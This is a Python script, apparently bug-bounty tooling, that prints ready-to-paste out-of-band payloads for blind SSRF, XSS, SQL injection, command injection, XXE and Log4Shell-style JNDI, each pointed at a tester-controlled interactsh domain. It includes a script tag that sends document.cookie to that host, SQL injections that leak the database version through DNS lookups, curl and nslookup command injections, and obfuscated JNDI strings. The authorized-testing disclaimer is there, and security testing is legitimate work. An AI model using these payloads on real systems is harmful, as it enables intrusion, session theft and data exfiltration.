#!/usr/bin/env python3
# =============================================================================
#  oob.py — out-of-band (OOB) payload generator for BLIND vulnerabilities
# -----------------------------------------------------------------------------
#  WHY THIS MATTERS
#    Reflected tests only catch bugs whose result shows up in the response.
#    The highest-impact bugs are often BLIND — the server makes a request, runs
#    a query, or parses XML, but you see nothing in the HTTP reply. You detect
#    these out-of-band: the payload makes the server call a domain YOU control,
#    and a listener records the hit. That's what separates beginner tooling from
#    serious bug-bounty tooling.
#
#  THE LISTENER (free, no infra)
#    We use ProjectDiscovery's public interactsh server via `interactsh-client`.
#    Run it in one terminal:
#        interactsh-client -v
#    It prints a unique domain like  c6xxxx.oast.fun  and then logs every DNS /
#    HTTP / SMTP callback to it. Copy that domain and pass it here:
#        python3 oob.py --domain c6xxxx.oast.fun
#    (Or use `./listen.sh` which launches the client and shows the domain.)
#
#  WHAT THIS SCRIPT DOES
#    Given your OOB domain, it emits ready-to-paste payloads for each blind
#    class (SSRF, XSS, SQLi, RCE/command-injection, XXE, Log4Shell-style JNDI),
#    each with a UNIQUE per-class sub-label so that when a callback lands you
#    know exactly which injection point fired (e.g. ssrf.c6xxxx.oast.fun).
#
#  STDLIB ONLY. python3 -I oob.py --domain <oob>
#
#  ⚠️ Authorized testing only. OOB payloads prove a server reached out to you;
#  only use them where you're permitted to test.
# =============================================================================
import argparse, sys

def payloads_for(oob: str):
    """Build the blind-payload set, each tagged with a per-class subdomain."""
    s = lambda label: f"{label}.{oob}"          # unique correlation host per class
    return {
        "Blind SSRF (put in any URL/host/webhook/callback param)": [
            f"http://{s('ssrf')}/",
            f"https://{s('ssrf')}/",
            f"//{s('ssrf')}/",
            # DNS-only variant for when HTTP egress is filtered but DNS leaks:
            f"http://{s('ssrfdns')}",
        ],
        "Blind XSS (store in name/bio/user-agent/referer/support-ticket fields)": [
            f'"><script src=//{s("bxss")}></script>',
            f"<img src=x onerror=\"import('//{s('bxss')}')\">",
            # XSS-hunter / interactsh style exfil beacon:
            f"<script>new Image().src='//{s('bxss')}/?c='+document.cookie</script>",
        ],
        "Blind SQLi (DNS-exfil via OOB; DB-specific)": [
            # MySQL (LOAD_FILE/UNC — Windows MySQL):
            f"' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT version()),'.{s('sqli')}\\\\a'))-- -",
            # MSSQL (xp_dirtree DNS lookup):
            f"'; exec master..xp_dirtree '\\\\{s('sqli')}\\a'-- -",
            # Oracle (UTL_INADDR):
            f"' || (SELECT UTL_INADDR.get_host_address('{s('sqli')}') FROM dual)-- -",
        ],
        "Blind RCE / command injection": [
            f"; curl http://{s('rce')}/",
            f"| nslookup {s('rce')}",
            f"$(curl http://{s('rce')}/)",
            f"`ping -c1 {s('rce')}`",
        ],
        "Blind XXE (XML parsers — external entity / OOB)": [
            f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://{s("xxe")}/">]><r>&x;</r>',
            # Parameter-entity OOB (when inline entities are blocked):
            f'<!DOCTYPE r [<!ENTITY % p SYSTEM "http://{s("xxeoob")}/e.dtd"> %p;]>',
        ],
        "Log4Shell-style JNDI (headers, UA, search fields)": [
            f"${{jndi:ldap://{s('log4j')}/a}}",
            f"${{jndi:dns://{s('log4j')}/a}}",
            f"${{${{lower:j}}ndi:${{lower:l}}dap://{s('log4j')}/a}}",  # obfuscated
        ],
    }

def main():
    ap = argparse.ArgumentParser(description="OOB payloads for blind vuln hunting (interactsh).")
    ap.add_argument("--domain", help="your interactsh OOB domain, e.g. c6xxxx.oast.fun")
    ap.add_argument("--class", dest="only", help="only one class substring (ssrf/xss/sqli/rce/xxe/log4j)")
    args = ap.parse_args()

    if not args.domain:
        print(__doc__)
        print("Run the listener first:\n    interactsh-client -v   (or ./tools/oob/listen.sh)\n"
              "then:  python3 oob.py --domain <the-printed-domain>", file=sys.stderr)
        sys.exit(1)

    print(f"# OOB payloads for {args.domain}")
    print(f"# A callback to  <label>.{args.domain}  proves the matching bug fired.\n")
    for title, items in payloads_for(args.domain).items():
        if args.only and args.only.lower() not in title.lower():
            continue
        print(f"## {title}")
        for p in items:
            print(p)
        print()

if __name__ == "__main__":
    main()
